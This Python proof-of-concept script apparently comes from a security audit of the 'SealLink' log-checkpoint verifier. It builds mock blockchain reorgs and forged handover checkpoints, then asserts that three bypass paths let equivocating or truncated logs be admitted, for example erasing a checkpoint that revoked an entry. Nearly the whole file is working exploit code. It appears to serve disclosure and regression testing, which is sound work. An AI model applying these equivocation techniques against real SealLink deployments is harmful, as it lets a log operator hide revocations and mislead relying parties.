#!/usr/bin/env python3
"""
PoC 03 (BLOCKER B-03): Residual draft.17 B-04 — Cross-Handover 0x14 Reorg Equivocation
Bypass via `is_head=False` (Path A: seq_term > ex_head.max_seq; Path B: seq_term <
ex_head.max_seq truncation; Path C: unpersisted predecessor parallel-fork equivocation).

Target: SealLink v1.0.0-draft.18 @ 4522c4baa63ca309034258e32f49db1fb4e2ef15
Exit 0 iff all exploits + negative controls reproduce cleanly.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))
sys.path.insert(0, str(ROOT))

import build_draft11_suite as bd11
import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def run_b03_cross_handover_reorg_equivocation() -> None:
    eco = bd11._build_log_ecosystem("d18-b03")
    cp1_env, cp1_tx = eco["cp1_env"], eco["cp1_tx"]
    cp2_env, cp2_tx = eco["cp2_env"], eco["cp2_tx"]
    iss_pin = cp1_env["payload"]["issuer"]
    iss_sk = eco["iss_role"]["sk"]
    seal_pol = eco["seal_pol"]
    seal_spk = rm._spk_hex(seal_pol)
    lid0 = eco["log_id"]
    gen_op0 = eco["gen_op"]

    v = sv.Tier1Verifier(enabled_modules=sv.Tier1Verifier._VALID_MODULES)

    # ------------------------------------------------------------------
    # Negative Control: Same-seq (seq == ex_head.max_seq == 1) reorg equivocation IS caught in draft.18!
    # ------------------------------------------------------------------
    ch1 = copy.deepcopy(eco["chain_at_cp1"])
    rm.normalize_chain_fixture(ch1)
    j_base = sv.FencedJournal(journal_id=_h32("b03-j-base"), chain_scope=("main", GENESIS_MAIN))
    assert v.verify_log_checkpoint(cp1_env, cp1_tx, sv.ChainView(ch1), journal=j_base).verdict == "ADMIT"
    assert j_base.log_heads[lid0]["max_seq"] == 1
    h_cp1 = ch1["txs"][cp1_tx]["confirmed_height"]

    # Build equivocating L_0 seq=1 (empty batch_root -> different checkpoint_state_id!) in a reorged block!
    cp1_evil_p = copy.deepcopy(cp1_env["payload"])
    cp1_evil_p["batch_count"] = 0
    cp1_evil_p["batch_root"] = sl.EMPTY_BATCH_ROOT
    cp1_evil_p["cumulative_entries_count"] = 0
    cp1_evil_env = sl.sign_envelope(cp1_evil_p, [iss_sk])
    cp1_evil_ca = sl.content_addr(cp1_evil_env)
    cp1_evil_tx = _h32("b03-cp1-evil-tx")
    new_bh_cp1 = _h32("b03-reorg-bh-cp1")

    ch_reorg = copy.deepcopy(eco["chain_at_cp1"])
    ch_reorg["txs"].pop(cp1_tx, None)
    ch_reorg["txs"][gen_op0["txid"]]["outputs"][str(gen_op0["vout"])]["spent_by_txid"] = cp1_evil_tx
    f_e1 = sl.encode_opreturn(0x14, cp1_evil_ca).hex()
    ch_reorg["txs"][cp1_evil_tx] = {
        "confirmed_height": h_cp1,
        "block_hash": new_bh_cp1,
        "inputs": [rm.make_policy_input(gen_op0["txid"], gen_op0["vout"], seal_pol)],
        "opreturn_hex": f_e1,
        "outputs": {
            "0": {"script_pubkey_hex": f_e1},
            "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000},
        },
    }
    for bh_k in [b for b, hh in list(ch_reorg.get("blocks", {}).items()) if hh == h_cp1]:
        ch_reorg["blocks"].pop(bh_k)
    ch_reorg.setdefault("blocks", {})[new_bh_cp1] = h_cp1
    ch_ctrl = copy.deepcopy(ch_reorg)
    rm.normalize_chain_fixture(ch_ctrl)
    r_ctrl = v.verify_log_checkpoint(cp1_evil_env, cp1_evil_tx, sv.ChainView(ch_ctrl), journal=copy.deepcopy(j_base))
    assert r_ctrl.verdict == "REFUSE" and r_ctrl.refusal_code == "LOG_COMPROMISED", f"Control failed: {r_ctrl}"

    # ------------------------------------------------------------------
    # EXPLOIT PATH A (seq_term > ex_head.max_seq):
    # Add L_0 seq=2 (terminal=True, handover_next_policy) on top of cp1_evil_tx, then hand over to L_1!
    # _authenticate_predecessor_chain verifies L_0 seq=2 with is_head=False -> skips L8216 jump-reorg check!
    # ------------------------------------------------------------------
    cp1_evil_sid = sl.checkpoint_state_id(cp1_evil_p)
    cp2_term_p = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.ckpt_leaf(1, cp1_evil_sid).hex(),
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": gen_op0,
        "handover_next_policy": seal_pol,
        "handover_next_vout": 1,
        "issuer": iss_pin,
        "log_id": lid0,
        "network": "main",
        "prev_checkpoint_id": cp1_evil_sid,
        "prev_log_outpoint": {"txid": cp1_evil_tx, "vout": 1},
        "role": "notary",
        "seq": 2,
        "terminal": True,
        "type": "seallink-log-checkpoint/1",
    }
    cp2_term_env = sl.sign_envelope(cp2_term_p, [iss_sk])
    cp2_term_ca = sl.content_addr(cp2_term_env)
    cp2_term_tx = _h32("b03-cp2-term-tx")
    f_t2 = sl.encode_opreturn(0x14, cp2_term_ca).hex()
    ch_reorg["txs"][cp1_evil_tx]["outputs"]["1"]["spent_by_txid"] = cp2_term_tx
    ch_reorg["txs"][cp2_term_tx] = {
        "confirmed_height": h_cp1 + 1,
        "inputs": [rm.make_policy_input(cp1_evil_tx, 1, seal_pol)],
        "opreturn_hex": f_t2,
        "outputs": {
            "0": {"script_pubkey_hex": f_t2},
            "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000},
        },
    }

    gen_op1 = {"txid": cp2_term_tx, "vout": 1}
    lid1 = sl.compute_log_id(
        "main", GENESIS_MAIN, "notary", iss_pin["name"], iss_pin["registration"], gen_op1,
        predecessor_log_id=lid0, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT,
    )
    l1_cp1_p = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": gen_op1,
        "issuer": iss_pin,
        "log_id": lid1,
        "network": "main",
        "next_log_policy": seal_pol,
        "next_log_vout": 1,
        "predecessor_log_id": lid0,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
        "prev_log_outpoint": gen_op1,
        "role": "notary",
        "seq": 1,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    l1_cp1_env = sl.sign_envelope(l1_cp1_p, [iss_sk])
    l1_cp1_ca = sl.content_addr(l1_cp1_env)
    l1_cp1_tx = _h32("b03-l1-cp1-tx")
    f_l1 = sl.encode_opreturn(0x14, l1_cp1_ca).hex()
    ch_reorg["txs"][cp2_term_tx]["outputs"]["1"]["spent_by_txid"] = l1_cp1_tx
    ch_reorg["txs"][l1_cp1_tx] = {
        "confirmed_height": h_cp1 + 2,
        "inputs": [rm.make_policy_input(cp2_term_tx, 1, seal_pol)],
        "opreturn_hex": f_l1,
        "outputs": {
            "0": {"script_pubkey_hex": f_l1},
            "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000},
        },
    }
    rm.sync_chain_tip(ch_reorg, h_cp1 + 12)
    rm.normalize_chain_fixture(ch_reorg)

    j_path_a = copy.deepcopy(j_base)
    r_path_a = v.verify_log_checkpoint(
        l1_cp1_env, l1_cp1_tx, sv.ChainView(ch_reorg),
        predecessor_chain=[{"checkpoint": cp2_term_env, "checkpoint_txid": cp2_term_tx}],
        journal=j_path_a,
    )

    # ------------------------------------------------------------------
    # EXPLOIT PATH B (seq_term < ex_head.max_seq truncation):
    # Journal holds L_0 at max_seq=2 (cp_2, which revoked X!). Reorg orphans cp_2 and
    # operator forks L_0 at seq=1 with terminal=True (erasing cp_2!) handing over to L_1_trunc!
    # Because is_head=False skips L8212 (`p["seq"] < ex_head["max_seq"]`), L_1_trunc is ADMITTED!
    # ------------------------------------------------------------------
    ch2 = copy.deepcopy(eco["chain_at_cp2"])
    rm.normalize_chain_fixture(ch2)
    j_path_b = copy.deepcopy(j_base)
    assert v.verify_log_checkpoint(cp2_env, cp2_tx, sv.ChainView(ch2), journal=j_path_b).verdict == "ADMIT"
    assert j_path_b.log_heads[lid0]["max_seq"] == 2

    # Fork L_0 at seq=1 with terminal=True, handover_next_policy (reorging out cp_1 & cp_2!)
    cp1_trunc_p = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": gen_op0,
        "handover_next_policy": seal_pol,
        "handover_next_vout": 1,
        "issuer": iss_pin,
        "log_id": lid0,
        "network": "main",
        "prev_log_outpoint": gen_op0,
        "role": "notary",
        "seq": 1,
        "terminal": True,
        "type": "seallink-log-checkpoint/1",
    }
    cp1_trunc_env = sl.sign_envelope(cp1_trunc_p, [iss_sk])
    cp1_trunc_ca = sl.content_addr(cp1_trunc_env)
    cp1_trunc_tx = _h32("b03-cp1-trunc-tx")
    f_tr1 = sl.encode_opreturn(0x14, cp1_trunc_ca).hex()

    gen_op_tr = {"txid": cp1_trunc_tx, "vout": 1}
    lid_tr = sl.compute_log_id(
        "main", GENESIS_MAIN, "notary", iss_pin["name"], iss_pin["registration"], gen_op_tr,
        predecessor_log_id=lid0, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT,
    )
    l1_tr_p = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": gen_op_tr,
        "issuer": iss_pin,
        "log_id": lid_tr,
        "network": "main",
        "next_log_policy": seal_pol,
        "next_log_vout": 1,
        "predecessor_log_id": lid0,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
        "prev_log_outpoint": gen_op_tr,
        "role": "notary",
        "seq": 1,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    l1_tr_env = sl.sign_envelope(l1_tr_p, [iss_sk])
    l1_tr_ca = sl.content_addr(l1_tr_env)
    l1_tr_tx = _h32("b03-l1-tr-tx")
    f_ltr = sl.encode_opreturn(0x14, l1_tr_ca).hex()

    ch_trunc = copy.deepcopy(eco["chain_at_cp1"])
    ch_trunc["txs"].pop(cp1_tx, None)
    ch_trunc["txs"][gen_op0["txid"]]["outputs"][str(gen_op0["vout"])]["spent_by_txid"] = cp1_trunc_tx
    new_bh_tr = _h32("b03-reorg-bh-tr")
    ch_trunc["txs"][cp1_trunc_tx] = {
        "confirmed_height": h_cp1,
        "block_hash": new_bh_tr,
        "inputs": [rm.make_policy_input(gen_op0["txid"], gen_op0["vout"], seal_pol)],
        "opreturn_hex": f_tr1,
        "outputs": {
            "0": {"script_pubkey_hex": f_tr1},
            "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000},
            "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000, "spent_by_txid": l1_tr_tx},
        },
    }
    ch_trunc["txs"][l1_tr_tx] = {
        "confirmed_height": h_cp1 + 1,
        "inputs": [rm.make_policy_input(cp1_trunc_tx, 1, seal_pol)],
        "opreturn_hex": f_ltr,
        "outputs": {
            "0": {"script_pubkey_hex": f_ltr},
            "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000},
        },
    }
    for bh_k in [b for b, hh in list(ch_trunc.get("blocks", {}).items()) if hh == h_cp1]:
        ch_trunc["blocks"].pop(bh_k)
    ch_trunc.setdefault("blocks", {})[new_bh_tr] = h_cp1
    rm.sync_chain_tip(ch_trunc, h_cp1 + 12)
    rm.normalize_chain_fixture(ch_trunc)

    r_path_b = v.verify_log_checkpoint(
        l1_tr_env, l1_tr_tx, sv.ChainView(ch_trunc),
        predecessor_chain=[{"checkpoint": cp1_trunc_env, "checkpoint_txid": cp1_trunc_tx}],
        journal=j_path_b,
    )

    # ------------------------------------------------------------------
    # EXPLOIT PATH C (Unpersisted Predecessor Parallel-Fork Equivocation):
    # Fresh verifier starts on L_1 via predecessor_chain=[cp2_term] -> L_0 is NEVER persisted!
    # Reorg then forks L_0 to cp1_trunc -> L_1_tr; SAME verifier ADMITS L_1_tr with expected_log_id=L_0!
    # ------------------------------------------------------------------
    j_path_c = sv.FencedJournal(journal_id=_h32("b03-j-c"), chain_scope=("main", GENESIS_MAIN))
    r_c1 = v.verify_log_checkpoint(
        l1_cp1_env, l1_cp1_tx, sv.ChainView(ch_reorg),
        predecessor_chain=[{"checkpoint": cp2_term_env, "checkpoint_txid": cp2_term_tx}],
        expected_log_id=lid0,
        journal=j_path_c,
    )
    assert r_c1.verdict == "ADMIT" and lid0 not in j_path_c.log_heads
    r_c2 = v.verify_log_checkpoint(
        l1_tr_env, l1_tr_tx, sv.ChainView(ch_trunc),
        predecessor_chain=[{"checkpoint": cp1_trunc_env, "checkpoint_txid": cp1_trunc_tx}],
        expected_log_id=lid0,
        journal=j_path_c,
    )

    print("[B-03 - Residual B-04 Cross-Handover 0x14 Reorg Equivocation Bypasses]")
    print(f"  Control (direct same-seq equivocation):             verdict={r_ctrl.verdict}/{r_ctrl.refusal_code}")
    print(f"  EXPLOIT Path A (seq_term=2 > max_seq=1 handover):   verdict={r_path_a.verdict}, closures={len(j_path_a.closures)}")
    print(f"  EXPLOIT Path B (seq_term=1 < max_seq=2 truncation): verdict={r_path_b.verdict}, closures={len(j_path_b.closures)}")
    print(f"  EXPLOIT Path C (unpersisted L_0 parallel fork):     c1={r_c1.verdict}, c2={r_c2.verdict}, closures={len(j_path_c.closures)}")

    assert r_path_a.verdict == "ADMIT" and len(j_path_a.closures) == 0
    assert r_path_b.verdict == "ADMIT" and len(j_path_b.closures) == 0
    assert r_c2.verdict == "ADMIT" and len(j_path_c.closures) == 0


if __name__ == "__main__":
    run_b03_cross_handover_reorg_equivocation()
    print("POC_03_REPRODUCED_OK")
